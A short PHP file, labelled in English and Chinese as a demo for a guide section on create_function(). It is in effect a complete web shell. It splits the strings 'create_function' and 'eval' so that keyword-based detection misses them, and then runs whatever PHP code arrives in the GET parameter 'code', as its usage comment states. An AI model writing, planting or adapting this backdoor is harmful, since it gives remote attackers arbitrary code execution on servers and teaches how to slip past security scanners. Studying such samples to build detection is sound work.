<?php
// Demo for Guide 13.7 create_function() Dynamic Function | 手册 13.7 create_function动态函数
// 间接调用 + 字符串混淆绕过关键字检测（PHP 7.2.0 起废弃，PHP 8.0.0 移除）
// 用法 Usage: GET code=<php_code>
$function='create'.'_function';
$function=$function('$code','ev'.'al'.'($_'.'GET'.'["code"]);');
$function();
